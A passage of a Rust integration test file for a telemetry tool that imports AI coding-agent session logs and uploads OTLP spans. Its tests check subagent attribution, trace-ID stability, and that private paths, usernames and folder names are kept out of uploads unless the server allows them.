    assert!(stdout.ends_with("gentrail setup status: complete\n"));
    assert!(
        home.join(".pi/agent/extensions/gentrail-local-user.js")
            .exists()
    );
    assert!(
        home.join(".omp/agent/extensions/gentrail-local-user.js")
            .exists()
    );

    let uploaded = serde_json::to_string(&server.take_otlp()).unwrap();
    assert!(uploaded.contains("omp-multi-1"));
    assert!(uploaded.contains("pi-multi-1"));
    assert!(!uploaded.contains("SUPER_PROPRIETARY_INTERNAL_CMD_TOKEN"));
    assert!(!uploaded.contains("ANOTHER_PROPRIETARY_INTERNAL_TOKEN"));
}

#[test]
fn subagent_attribution_covers_codex_omp_claude_and_agy_usage_and_tools() {
    fn span_attr<'a>(span: &'a Value, key: &str) -> Option<&'a str> {
        span["attributes"]
            .as_array()?
            .iter()
            .find(|a| a["key"].as_str() == Some(key))
            .and_then(|a| a["value"]["stringValue"].as_str())
    }
    fn collect_spans(batches: Vec<Value>) -> Vec<Value> {
        batches
            .into_iter()
            .flat_map(|batch| {
                batch["resourceSpans"][0]["scopeSpans"][0]["spans"]
                    .as_array()
                    .cloned()
                    .unwrap_or_default()
            })
            .collect()
    }

    let server = MockServer::start("subagent-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let opts = ImportOptions {
        window_days: None,
        resume: false,
        retry_base_ms: 0,
        ..ImportOptions::default()
    };

    // 1. Codex child subagent rollout with source.subagent.thread_spawn.parent_thread_id.
    let codex_dir = home.join(".codex/sessions/2026/12/24");
    fs::create_dir_all(&codex_dir).unwrap();
    fs::write(
        codex_dir.join("rollout-child.jsonl"),
        concat!(
            r#"{"timestamp":"2026-12-24T00:00:00Z","type":"session_meta","payload":{"id":"codex-child-1","cwd":"/repo","source":{"subagent":{"thread_spawn":{"parent_thread_id":"codex-parent-1","depth":1}}}}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:01Z","type":"turn_context","payload":{"model":"gpt-5.4","turn_id":"t1"}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:02Z","type":"response_item","payload":{"type":"function_call","name":"exec_command","call_id":"cx-c1","arguments":"{\"cmd\":\"cargo test\"}"}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:03Z","type":"response_item","payload":{"type":"function_call_output","call_id":"cx-c1","output":"{\"exit_code\":0}"}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:04Z","type":"event_msg","payload":{"type":"token_count","info":{"last_token_usage":{"input_tokens":500,"cached_input_tokens":100,"output_tokens":80},"total_token_usage":{"input_tokens":500,"cached_input_tokens":100,"output_tokens":80,"total_tokens":580}}}}"#, "\n",
        ),
    )
    .unwrap();
    Connection::new(
        Agent::Codex,
        &server.addr,
        "subagent-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let codex_rep = import_history_with_options(home, Agent::Codex, &opts, None).unwrap();
    assert_eq!(codex_rep.usage_records_found, 1);
    assert_eq!(codex_rep.tool_calls_found, 1);
    let codex_spans = collect_spans(server.take_otlp());
    let codex_usage = codex_spans
        .iter()
        .find(|s| span_attr(s, "gentrail.usage.record") == Some("true"))
        .unwrap();
    assert_eq!(
        span_attr(codex_usage, "gentrail.usage.subagent"),
        Some("true")
    );
    assert_eq!(span_attr(codex_usage, "gentrail.subagent"), Some("true"));
    assert_eq!(span_attr(codex_usage, "session.id"), Some("codex-parent-1"));
    assert_eq!(
        span_attr(codex_usage, "gentrail.parent_session_id"),
        Some("codex-parent-1")
    );
    assert_eq!(
        span_attr(codex_usage, "gentrail.child_session_id"),
        Some("codex-child-1")
    );
    let codex_tool = codex_spans
        .iter()
        .find(|s| span_attr(s, "openinference.span.kind") == Some("TOOL"))
        .unwrap();
    assert_eq!(span_attr(codex_tool, "gentrail.subagent"), Some("true"));
    assert_eq!(span_attr(codex_tool, "session.id"), Some("codex-parent-1"));
    assert_eq!(
        span_attr(codex_tool, "gentrail.parent_session_id"),
        Some("codex-parent-1")
    );
    assert_eq!(
        span_attr(codex_tool, "gentrail.child_session_id"),
        Some("codex-child-1")
    );

    // 2. OMP child session with parentSession path AND inline parentToolCallId.
    let omp_dir = home.join(".omp/agent/sessions");
    fs::create_dir_all(&omp_dir).unwrap();
    fs::write(
        omp_dir.join("child.jsonl"),
        concat!(
            r#"{"type":"session","id":"omp-child-1","parentSession":"/Users/secret-user/.omp/agent/sessions/omp-parent-1.jsonl","timestamp":"2026-12-24T00:00:00Z"}"#, "\n",
            r#"{"type":"message","timestamp":"2026-12-24T00:00:01Z","message":{"role":"assistant","model":"claude-opus-4-6","parentToolCallId":"task-root-7","usage":{"input":1000,"output":200,"cacheRead":0,"cacheWrite":0},"content":[{"type":"toolCall","id":"omp-tc-1","name":"bash","arguments":{"command":"echo ok"}}]}}"#, "\n",
        ),
    )
    .unwrap();
    Connection::new(
        Agent::Omp,
        &server.addr,
        "subagent-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let omp_rep = import_history_with_options(home, Agent::Omp, &opts, None).unwrap();
    assert_eq!(omp_rep.usage_records_found, 1);
    let omp_batches = server.take_otlp();
    assert!(
        !serde_json::to_string(&omp_batches)
            .unwrap()
            .contains("secret-user")
    );
    let omp_spans = collect_spans(omp_batches);
    let omp_usage = omp_spans
        .iter()
        .find(|s| span_attr(s, "gentrail.usage.record") == Some("true"))
        .unwrap();
    assert_eq!(
        span_attr(omp_usage, "gentrail.usage.subagent"),
        Some("true")
    );
    assert_eq!(span_attr(omp_usage, "session.id"), Some("omp-parent-1"));
    assert_eq!(
        span_attr(omp_usage, "gentrail.parent_session_id"),
        Some("omp-parent-1")
    );
    assert_eq!(
        span_attr(omp_usage, "gentrail.child_session_id"),
        Some("omp-child-1")
    );
    assert_eq!(
        span_attr(omp_usage, "gentrail.parent_tool_call_id"),
        Some("task-root-7")
    );

    // 3. pi child session with parentSession path AND inline parentToolCallId.
    let pi_dir = home.join(".pi/agent/sessions");
    fs::create_dir_all(&pi_dir).unwrap();
    fs::write(
        pi_dir.join("pi-child.jsonl"),
        concat!(
            r#"{"type":"session","id":"pi-child-1","parentSession":"/home/secret-dev/.pi/agent/sessions/pi-parent-1.jsonl","timestamp":"2026-12-24T00:00:00Z"}"#, "\n",
            r#"{"type":"message","timestamp":"2026-12-24T00:00:01Z","message":{"role":"assistant","model":"claude-sonnet-4-6","parentToolCallId":"pi-task-3","usage":{"input":750,"output":120,"cacheRead":0,"cacheWrite":0},"content":[{"type":"toolCall","id":"pi-tc-1","name":"bash","arguments":{"command":"echo pi-ok"}}]}}"#, "\n",
        ),
    )
    .unwrap();
    Connection::new(
        Agent::Pi,
        &server.addr,
        "subagent-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let pi_rep = import_history_with_options(home, Agent::Pi, &opts, None).unwrap();
    assert_eq!(pi_rep.usage_records_found, 1);
    assert_eq!(pi_rep.tool_calls_found, 1);
    let pi_batches = server.take_otlp();
    assert!(
        !serde_json::to_string(&pi_batches)
            .unwrap()
            .contains("secret-dev")
    );
    let pi_spans = collect_spans(pi_batches);
    let pi_usage = pi_spans
        .iter()
        .find(|s| span_attr(s, "gentrail.usage.record") == Some("true"))
        .unwrap();
    assert_eq!(span_attr(pi_usage, "gentrail.usage.subagent"), Some("true"));
    assert_eq!(span_attr(pi_usage, "session.id"), Some("pi-parent-1"));
    assert_eq!(
        span_attr(pi_usage, "gentrail.parent_session_id"),
        Some("pi-parent-1")
    );
    assert_eq!(
        span_attr(pi_usage, "gentrail.child_session_id"),
        Some("pi-child-1")
    );
    assert_eq!(
        span_attr(pi_usage, "gentrail.parent_tool_call_id"),
        Some("pi-task-3")
    );
    let pi_tool = pi_spans
        .iter()
        .find(|s| span_attr(s, "openinference.span.kind") == Some("TOOL"))
        .unwrap();
    assert_eq!(span_attr(pi_tool, "gentrail.subagent"), Some("true"));
    assert_eq!(span_attr(pi_tool, "session.id"), Some("pi-parent-1"));
    assert_eq!(
        span_attr(pi_tool, "gentrail.parent_tool_call_id"),
        Some("pi-task-3")
    );

    // 4. Claude Code subagent under <parent>/subagents/agent-1.jsonl without sessionId.
    let claude_sub = home.join(".claude/projects/demo/claude-parent-9/subagents");
    fs::create_dir_all(&claude_sub).unwrap();
    fs::write(
        claude_sub.join("agent-a1.jsonl"),
        concat!(
            r#"{"type":"assistant","timestamp":"2026-12-24T00:00:01Z","isSidechain":true,"message":{"id":"msg-1","role":"assistant","model":"claude-sonnet-4-6","usage":{"input_tokens":400,"output_tokens":50},"content":[{"type":"tool_use","id":"cl-1","name":"Bash","input":{"command":"ls"}}]}}"#, "\n",
        ),
    )
    .unwrap();
    Connection::new(
        Agent::Claude,
        &server.addr,
        "subagent-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    let claude_rep = import_history_with_options(home, Agent::Claude, &opts, None).unwrap();
    assert_eq!(claude_rep.usage_records_found, 1);
    let claude_spans = collect_spans(server.take_otlp());
    let claude_tool = claude_spans
        .iter()
        .find(|s| span_attr(s, "openinference.span.kind") == Some("TOOL"))
        .unwrap();
    assert_eq!(span_attr(claude_tool, "gentrail.subagent"), Some("true"));
    assert_eq!(
        span_attr(claude_tool, "session.id"),
        Some("claude-parent-9")
    );
    assert_eq!(
        span_attr(claude_tool, "gentrail.parent_session_id"),
        Some("claude-parent-9")
    );

    // 5. Antigravity subagent + swarm worker resolved via brain/<parent>/.system_generated/.
    let agy_root = home.join(".gemini/antigravity-cli");
    let agy_convs = agy_root.join("conversations");
    let agy_sub = agy_root.join("brain/parent-conv-1/.system_generated/subagents");
    let agy_swarm = agy_root.join("brain/parent-conv-1/.system_generated/swarm");
    fs::create_dir_all(&agy_convs).unwrap();
    fs::create_dir_all(&agy_sub).unwrap();
    fs::create_dir_all(&agy_swarm).unwrap();

    fs::write(
        agy_sub.join("child-sub-1.json"),
        json!({"conversationId": "child-sub-1", "state": "done"}).to_string(),
    )
    .unwrap();
    fs::write(
        agy_swarm.join("members.json"),
        json!({
            "title": "demo",
            "members": {
                "coordinator": {"role": "coordinator", "conversation_id": "parent-conv-1"},
                "worker-1": {"role": "worker", "conversation_id": "child-swarm-1"}
            }
        })
        .to_string(),
    )
    .unwrap();

    let write_agy_db = |name: &str, traj: &str, cascade: &str| {
        let db = rusqlite::Connection::open(agy_convs.join(format!("{name}.db"))).unwrap();
        db.execute_batch(include_str!("fixtures/agy.sql")).unwrap();
        db.execute_batch(
            "CREATE TABLE trajectory_meta (trajectory_id TEXT PRIMARY KEY, cascade_id TEXT);
             CREATE TABLE gen_metadata (idx INTEGER PRIMARY KEY, data BLOB);",
        )
        .unwrap();
        db.execute(
            "INSERT INTO trajectory_meta (trajectory_id, cascade_id) VALUES (?1, ?2)",
            rusqlite::params![traj, cascade],
        )
        .unwrap();
        // Minimal GenMetadataRow: f1=response(f4=usage(f2=1200,f3=300), f19=model), f4=gen_id
        let mut usage = Vec::new();
        usage.extend_from_slice(&[0x10, 0xb0, 0x09]);
        usage.extend_from_slice(&[0x18, 0xac, 0x02]);
        let mut resp = Vec::new();
        resp.push(0x22);
        resp.push(usage.len() as u8);
        resp.extend_from_slice(&usage);
        let model = b"gemini-2.5-pro";
        resp.extend_from_slice(&[0x9a, 0x01, model.len() as u8]);
        resp.extend_from_slice(model);
        let mut row = Vec::new();
        row.push(0x0a);
        row.push(resp.len() as u8);
        row.extend_from_slice(&resp);
        let gen_id = b"gen-1";
        row.extend_from_slice(&[0x22, gen_id.len() as u8]);
        row.extend_from_slice(gen_id);
        db.execute("INSERT INTO gen_metadata (idx, data) VALUES (0, ?1)", [row])
            .unwrap();
    };
    write_agy_db("parent-conv-1", "traj-parent-1", "parent-conv-1");
    write_agy_db("child-sub-1", "traj-sub-1", "child-sub-1");
    write_agy_db("child-swarm-1", "traj-swarm-1", "child-swarm-1");

    Connection::new(
        Agent::Agy,
        &server.addr,
        "subagent-key",
        None,
        WhenUnreachable::Allow,
    )
    .unwrap()
    .save(home)
    .unwrap();
    server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
    let agy_rep = import_history_with_options(home, Agent::Agy, &opts, None).unwrap();
    assert_eq!(agy_rep.sessions_found, 3);
    assert_eq!(agy_rep.usage_records_found, 3);
    let agy_spans = collect_spans(server.take_otlp());
    let sub_usages: Vec<_> = agy_spans
        .iter()
        .filter(|s| {
            span_attr(s, "gentrail.usage.record") == Some("true")
                && span_attr(s, "gentrail.usage.subagent") == Some("true")
        })
        .collect();
    assert_eq!(
        sub_usages.len(),
        2,
        "expected subagent + swarm worker usages"
    );
    for s in &sub_usages {
        assert_eq!(span_attr(s, "session.id"), Some("traj-parent-1"));
        assert_eq!(
            span_attr(s, "gentrail.parent_session_id"),
            Some("traj-parent-1")
        );
        assert!(matches!(
            span_attr(s, "gentrail.child_session_id"),
            Some("traj-sub-1" | "traj-swarm-1")
        ));
    }
    let parent_usage = agy_spans
        .iter()
        .find(|s| {
            span_attr(s, "gentrail.usage.record") == Some("true")
                && span_attr(s, "gentrail.usage.subagent") == Some("false")
        })
        .unwrap();
    assert_eq!(span_attr(parent_usage, "session.id"), Some("traj-parent-1"));
    // Antigravity records no folder, which differs from a hidden one.
    assert_eq!(
        span_attr(parent_usage, "gentrail.session.project_state"),
        Some("none")
    );
    let sub_tools: Vec<_> = agy_spans
        .iter()
        .filter(|s| {
            span_attr(s, "openinference.span.kind") == Some("TOOL")
                && span_attr(s, "gentrail.subagent") == Some("true")
        })
        .collect();
    assert!(sub_tools.len() >= 2);

    // 6. Live PostToolUse hooks preserve subagent lineage for pi/omp and agy.
    let live_pi = json!({
        "hook_event_name": "PostToolUse",
        "session_id": "pi-live-child",
        "parent_session_id": "/Users/alice/.pi/agent/sessions/pi-live-parent.jsonl",
        "tool_use_id": "live-call-1",
        "parentToolCallId": "live-parent-call-9",
        "tool_name": "bash",
        "tool_input": {"command": "cargo test"},
        "tool_response": {"isError": false}
    })
    .to_string();
    let _ = gentrail_local::hook::run_for_agent(
        &Scope::User,
        Some(home),
        gentrail_local::scope::Mode::Observe,
        Some(Agent::Pi),
        &mut live_pi.as_bytes(),
    );
    let live_pi_spans = collect_spans(server.take_otlp());
    let live_pi_tool = live_pi_spans
        .iter()
        .find(|s| span_attr(s, "openinference.span.kind") == Some("TOOL"))
        .unwrap();
    assert_eq!(span_attr(live_pi_tool, "gentrail.subagent"), Some("true"));
    assert_eq!(
        span_attr(live_pi_tool, "session.id"),
        Some("pi-live-parent")
    );
    assert_eq!(
        span_attr(live_pi_tool, "gentrail.parent_session_id"),
        Some("pi-live-parent")
    );
    assert_eq!(
        span_attr(live_pi_tool, "gentrail.child_session_id"),
        Some("pi-live-child")
    );
    assert_eq!(
        span_attr(live_pi_tool, "gentrail.parent_tool_call_id"),
        Some("live-parent-call-9")
    );

    let live_agy = json!({
        "hookEventName": "PostToolUse",
        "conversationId": "agy-child-conv",
        "parentConversationId": "agy-parent-conv",
        "isSubagent": true,
        "toolCall": {
            "id": "agy-call-1",
            "parentToolCallId": "agy-invoke-7",
            "name": "run_command",
            "args": {"CommandLine": "ls"}
        },
        "result": {"ok": true}
    })
    .to_string();
    let _ = gentrail_local::hook::agy_for_agent(
        &Scope::User,
        Some(home),
        gentrail_local::scope::Mode::Observe,
        Some(Agent::Agy),
        &mut live_agy.as_bytes(),
    );
    let live_agy_spans = collect_spans(server.take_otlp());
    let live_agy_tool = live_agy_spans
        .iter()
        .find(|s| span_attr(s, "openinference.span.kind") == Some("TOOL"))
        .unwrap();
    assert_eq!(span_attr(live_agy_tool, "gentrail.subagent"), Some("true"));
    assert_eq!(
        span_attr(live_agy_tool, "session.id"),
        Some("agy-parent-conv")
    );
    assert_eq!(
        span_attr(live_agy_tool, "gentrail.parent_session_id"),
        Some("agy-parent-conv")
    );
    assert_eq!(
        span_attr(live_agy_tool, "gentrail.child_session_id"),
        Some("agy-child-conv")
    );
    assert_eq!(
        span_attr(live_agy_tool, "gentrail.parent_tool_call_id"),
        Some("agy-invoke-7")
    );

    // 7. CLI harnesses discovery & schema output expose all 5 built-ins + custom template.
    let list_out = std::process::Command::new(support::gentrail_bin())
        .args(["harnesses", "list", "--json", "--home"])
        .arg(home)
        .output()
        .unwrap();
    assert!(list_out.status.success());
    let list_json: Value = serde_json::from_slice(&list_out.stdout).unwrap();
    let ids: Vec<&str> = list_json["harnesses"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|h| h["id"].as_str())
        .collect();
    for expected in ["agy", "claude", "codex", "omp", "pi"] {
        assert!(ids.contains(&expected), "missing harness {expected}");
    }
    let schema_out = std::process::Command::new(support::gentrail_bin())
        .args(["harnesses", "schema"])
        .output()
        .unwrap();
    assert!(schema_out.status.success());
    let schema_json: Value = serde_json::from_slice(&schema_out.stdout).unwrap();
    assert_eq!(
        schema_json["live_hook_contract"]["stdin_event"]["parent_session_id"],
        "optional-parent-session-id-for-subagents"
    );
}

fn span_text<'a>(span: &'a Value, key: &str) -> Option<&'a str> {
    span["attributes"]
        .as_array()?
        .iter()
        .find(|a| a["key"].as_str() == Some(key))
        .and_then(|a| a["value"]["stringValue"].as_str())
}

fn otlp_spans(batches: &[Value]) -> Vec<Value> {
    batches
        .iter()
        .flat_map(|batch| {
            batch["resourceSpans"][0]["scopeSpans"][0]["spans"]
                .as_array()
                .cloned()
                .unwrap_or_default()
        })
        .collect()
}

fn uploaded_spans(server: &MockServer) -> Vec<Value> {
    otlp_spans(&server.take_otlp())
}

fn connect(server: &MockServer, home: &std::path::Path, agent: Agent, key: &'static str) {
    Connection::new(agent, &server.addr, key, None, WhenUnreachable::Allow)
        .unwrap()
        .save(home)
        .unwrap();
}

fn whole_history() -> ImportOptions {
    ImportOptions {
        window_days: None,
        resume: false,
        retry_base_ms: 0,
        ..ImportOptions::default()
    }
}

// One session file whose model name identifies its usage record.
fn write_transcript(path: &std::path::Path, header: &Value, model: &str) {
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    let call = json!({
        "type": "message", "id": format!("entry-{model}"),
        "timestamp": "2026-12-24T00:00:01Z",
        "message": {
            "role": "assistant", "model": model,
            "usage": {"input": 100, "output": 20, "cacheRead": 0, "cacheWrite": 0},
            "content": [{"type": "toolCall", "id": format!("call-{model}"),
                "name": "bash", "arguments": {"command": "echo ok"}}]
        }
    });
    fs::write(path, format!("{header}\n{call}\n")).unwrap();
}

#[test]
fn omp_layout_and_fork_reason_decide_who_made_each_model_call() {
    let server = MockServer::start("lineage-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let project = home.join(".omp/agent/sessions/-demo-");
    let header = |id: &str| json!({"type": "session", "id": id, "cwd": "/work/demo"});
    let main = project.join("2026-12-24_main-1.jsonl");
    write_transcript(&main, &header("main-1"), "main-model");
    // A title slot comes before the header in newer files.
    let body = fs::read_to_string(&main).unwrap();
    fs::write(
        &main,
        format!("{}\n{body}", json!({"type": "title", "title": "x"})),
    )
    .unwrap();

    let nested = project.join("2026-12-24_main-1");
    write_transcript(&nested.join("Scout.jsonl"), &header("scout"), "scout-model");
    write_transcript(
        &nested.join("Scout/Deep.jsonl"),
        &header("deep"),
        "deep-model",
    );
    write_transcript(
        &nested.join("__advisor.jsonl"),
        &header("adv"),
        "advisor-model",
    );
    write_transcript(
        &nested.join("Scout/__advisor.review.jsonl"),
        &header("adv-2"),
        "advisor-two-model",
    );
    // Rewinds, forks and older branches also name a parent session.
    for (id, trigger) in [("rewound", Some("rewind")), ("branched", None)] {
        let mut fork = header(id);
        fork["parentSession"] = json!("main-1");
        if let Some(trigger) = trigger {
            fork["forkTrigger"] = json!(trigger);
        }
        write_transcript(
            &project.join(format!("{id}.jsonl")),
            &fork,
            &format!("{id}-model"),
        );
    }
    connect(&server, home, Agent::Omp, "lineage-key");
    let report = import_history_with_options(home, Agent::Omp, &whole_history(), None).unwrap();
    assert_eq!(report.usage_records_found, 7);

    let spans = uploaded_spans(&server);
    let rows: BTreeMap<_, _> = spans
        .iter()
        .filter(|s| span_text(s, "gentrail.usage.record") == Some("true"))
        .map(|s| {
            (
                span_text(s, "gen_ai.request.model").unwrap(),
                [
                    "session.id",
                    "gentrail.usage.subagent",
                    "gentrail.advisor",
                    "gentrail.parent_session_id",
                    "gentrail.child_session_id",
                ]
                .map(|key| span_text(s, key)),
            )
        })
        .collect();
    let main = Some("main-1");
    let (yes, no) = (Some("true"), Some("false"));
    let expected = BTreeMap::from([
        ("main-model", [main, no, None, None, None]),
        ("scout-model", [main, yes, None, main, Some("scout")]),
        ("deep-model", [main, yes, None, main, Some("deep")]),
        ("advisor-model", [main, no, yes, main, Some("adv")]),
        ("advisor-two-model", [main, no, yes, main, Some("adv-2")]),
        ("rewound-model", [Some("rewound"), no, None, None, None]),
        ("branched-model", [Some("branched"), no, None, None, None]),
    ]);
    assert_eq!(rows, expected);
}

// Nobody asks an omp advisor for a review: omp writes the message itself. Without a
// number from the session, a copy of the file would send its calls as others.
#[test]
fn a_moved_omp_advisor_keeps_the_requests_of_its_calls() {
    let server = MockServer::start("advisor-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let sessions = temp.path().join(".omp/agent/sessions");
    let entry = |id: &str, message: Value| json!({"type": "message", "id": id, "timestamp": "2026-12-24T00:00:01Z", "message": message});
    let review = |id: &str| {
        entry(
            id,
            json!({"role": "user", "content": "session update", "synthetic": true, "attribution": "agent"}),
        )
    };
    let call = |id: &str| {
        entry(
            id,
            json!({"role": "assistant", "model": id, "content": [], "usage": {"input": 100, "output": 20, "cacheRead": 0, "cacheWrite": 0}}),
        )
    };
    let lines = [
        json!({"type": "session", "id": "adv", "cwd": "/work/demo"}),
        review("review-1"),
        call("one"),
        call("two"),
        review("review-2"),
        call("three"),
    ]
    .map(|line| format!("{line}\n"))
    .concat();
    connect(&server, temp.path(), Agent::Omp, "advisor-key");
    let mut turns: BTreeMap<String, BTreeSet<String>> = BTreeMap::new();
    for project in ["-before-", "-after-"] {
        let main = sessions.join(project).join("main-1.jsonl");
        write_transcript(&main, &json!({"type": "session", "id": "main-1"}), "main");
        let nested = sessions.join(project).join("main-1");
        fs::create_dir_all(&nested).unwrap();
        fs::write(nested.join("__advisor.jsonl"), &lines).unwrap();
        import_history_with_options(temp.path(), Agent::Omp, &whole_history(), None).unwrap();
        fs::remove_dir_all(sessions.join(project)).unwrap();
    }
    for span in uploaded_spans(&server) {
        if span_text(&span, "gentrail.advisor") == Some("true")
            && span_text(&span, "gentrail.usage.record") == Some("true")
        {
            let text = |key| span_text(&span, key).unwrap().to_owned();
            turns
                .entry(text("gen_ai.request.model"))
                .or_default()
                .insert(text("gentrail.usage.turn_id"));
        }
    }
    assert_eq!(turns.len(), 3);
    assert!(turns.values().all(|ids| ids.len() == 1), "{turns:?}");
    assert_eq!(turns["one"], turns["two"]);
    assert_ne!(turns["one"], turns["three"]);
}

// Releases before subagent attribution keyed every record on the session that
// wrote it. The server keeps one row per trace ID, so a different key would
// count the same model call twice after an upgrade.
#[test]
fn attributing_a_subagent_keeps_the_trace_ids_of_earlier_imports() {
    let server = MockServer::start("stable-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let omp = home.join(".omp/agent/sessions/-demo-/main-1/Scout.jsonl");
    write_transcript(
        &home.join(".omp/agent/sessions/-demo-/main-1.jsonl"),
        &json!({"type": "session", "id": "main-1"}),
        "main-model",
    );
    write_transcript(
        &omp,
        &json!({"type": "session", "id": "scout", "parentSession": "main-1", "forkTrigger": "task"}),
        "scout-model",
    );
    let codex = home.join(".codex/sessions/2026/12/24/rollout-child.jsonl");
    fs::create_dir_all(codex.parent().unwrap()).unwrap();
    fs::write(
        &codex,
        concat!(
            r#"{"timestamp":"2026-12-24T00:00:00Z","type":"session_meta","payload":{"id":"child","source":{"subagent":{"thread_spawn":{"parent_thread_id":"parent"}}}}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:01Z","type":"turn_context","payload":{"model":"gpt-5.4","turn_id":"t1"}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:02Z","type":"response_item","payload":{"type":"function_call","name":"exec_command","call_id":"call-codex","arguments":"{}"}}"#, "\n",
            r#"{"timestamp":"2026-12-24T00:00:04Z","type":"event_msg","payload":{"type":"token_count","info":{"last_token_usage":{"input_tokens":500,"output_tokens":80},"total_token_usage":{"input_tokens":500,"output_tokens":80,"total_tokens":580}}}}"#, "\n",
        ),
    )
    .unwrap();
    let id = |seed: String| {
        use sha2::Digest as _;
        sha2::Sha256::digest(seed.as_bytes())[..16]
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect::<String>()
    };
    for (agent, name, path, session, model, call, record) in [
        (
            Agent::Omp,
            "omp",
            &omp,
            "scout",
            "scout-model",
            "call-scout-model",
            1,
        ),
        (
            Agent::Codex,
            "codex",
            &codex,
            "child",
            "gpt-5.4",
            "call-codex",
            3,
        ),
    ] {
        connect(&server, home, agent, "stable-key");
        import_history_with_options(home, agent, &whole_history(), None).unwrap();
        let spans = uploaded_spans(&server);
        let usage = spans
            .iter()
            .find(|s| {
                span_text(s, "gentrail.usage.record") == Some("true")
                    && span_text(s, "gen_ai.request.model") == Some(model)
            })
            .unwrap();
        assert_eq!(span_text(usage, "gentrail.usage.subagent"), Some("true"));
        assert_eq!(
            usage["traceId"].as_str().unwrap(),
            id(format!(
                "usage\0{name}\0history-import\0gentrail-{name}\0{session}\0import:{}#{record}\0{model}",
                path.display()
            ))
        );
        let tool = spans
            .iter()
            .find(|s| {
                span_text(s, "openinference.span.kind") == Some("TOOL")
                    && span_text(s, "gen_ai.tool.call.id") == Some(call)
            })
            .unwrap();
        assert_eq!(
            tool["traceId"].as_str().unwrap(),
            id(format!(
                "execution\0{name}\0history-import\0gentrail-{name}\0{session}\0{call}"
            ))
        );
    }
}

fn projects_by_model(spans: &[Value]) -> BTreeMap<&str, (Option<&str>, Option<&str>)> {
    spans
        .iter()
        .filter(|s| span_text(s, "gentrail.usage.record") == Some("true"))
        .map(|s| {
            (
                span_text(s, "gen_ai.request.model").unwrap(),
                (
                    span_text(s, "gentrail.session.project"),
                    span_text(s, "gentrail.session.project_state"),
                ),
            )
        })
        .collect()
}

#[test]
fn imports_send_a_folder_name_only_when_the_organization_allows_it() {
    let server = MockServer::start("project-key", "allow");
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let omp = home.join(".omp/agent/sessions/-demo-");
    let folder = |id: &str, cwd: Value| json!({"type": "session", "id": id, "cwd": cwd});
    write_transcript(
        &omp.join("main-1.jsonl"),
        &folder("main-1", json!("/work/client/acme-api")),
        "main-model",
    );
    // A subagent can run in a scratch copy. It still works for the project.
    write_transcript(
        &omp.join("main-1/Scout.jsonl"),
        &folder("scout", json!("/work/scratch/copy-7")),
        "scout-model",
    );
    write_transcript(
        &omp.join("home.jsonl"),
        &folder("home", json!(home)),
        "home-model",
    );
    write_transcript(
        &omp.join("missing.jsonl"),
        &folder("missing", Value::Null),
        "missing-model",
    );
    write_transcript(
        &omp.join("private.jsonl"),
        &folder("private", json!("/work/client/jane.doe@example.com")),
        "private-model",
    );
    connect(&server, home, Agent::Omp, "project-key");
    let import = || import_history_with_options(home, Agent::Omp, &whole_history(), None);

    server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
    assert_eq!(import().unwrap().project_names, Some("sent"));
    let spans = uploaded_spans(&server);
    let payload = serde_json::to_string(&spans).unwrap();
    for private in ["/work", "client", "copy-7", "jane.doe"] {
        assert!(!payload.contains(private), "{private} left the machine");
    }
    assert_eq!(
        projects_by_model(&spans),
        BTreeMap::from([
            ("main-model", (Some("acme-api"), None)),
            ("scout-model", (Some("acme-api"), None)),
            ("home-model", (None, Some("none"))),
            ("missing-model", (None, Some("none"))),
            ("private-model", (None, Some("withheld"))),
        ])
    );

    // The setting is off. Say so instead of leaving an unexplained gap.
    server.set_controls("200 OK", json!({"controls": {}}));
    assert_eq!(import().unwrap().project_names, Some("hidden"));
    let spans = uploaded_spans(&server);
    assert!(!serde_json::to_string(&spans).unwrap().contains("acme-api"));
    assert!(
        projects_by_model(&spans)
            .values()
            .all(|row| *row == (None, Some("hidden")))
    );

    // The server keeps the first copy of a record, so names missing from this
    // upload could never be added. Stop before sending anything.
    server.set_controls("503 Service Unavailable", json!({}));
    let error = import().unwrap_err();
    assert!(error.contains("folder names"), "{error}");
    assert!(uploaded_spans(&server).is_empty());

    // With nothing to send, no name is needed, so the import still succeeds.
    let empty = tempfile::tempdir().unwrap();
    connect(&server, empty.path(), Agent::Omp, "project-key");
    let idle = import_history_with_options(empty.path(), Agent::Omp, &whole_history(), None);
    assert_eq!(idle.unwrap().project_names, None);
    let resume = || {
        let options = ImportOptions {
            resume: true,
            ..whole_history()
        };
        import_history_with_options(home, Agent::Omp, &options, None).unwrap()
    };
    server.set_controls("200 OK", json!({"controls": {}}));
    let sessions = resume().sessions_found;
    assert!(sessions > 0);
    uploaded_spans(&server);
    server.set_controls("503 Service Unavailable", json!({}));
    let unchanged = resume();
    assert_eq!(unchanged.sessions_skipped_resumed, sessions);
    assert_eq!(unchanged.project_names, None);
    assert!(uploaded_spans(&server).is_empty());

    // A server without the setting gets neither a name nor a reason.
    server.controls.lock().unwrap().take();
    assert_eq!(import().unwrap().project_names, Some("unsupported"));
    assert!(
        projects_by_model(&uploaded_spans(&server))
            .values()
            .all(|row| *row == (None, None))
    );
}

#[test]
fn claude_and_codex_imports_name_the_first_recorded_folder() {
    let server = MockServer::start("projects-key", "allow");
    server.set_controls("200 OK", json!({"controls": {}, "session_project": "on"}));
    let temp = tempfile::tempdir().unwrap();
    let home = temp.path();
    let write = |rel: &str, lines: &[Value]| {
        let path = home.join(rel);
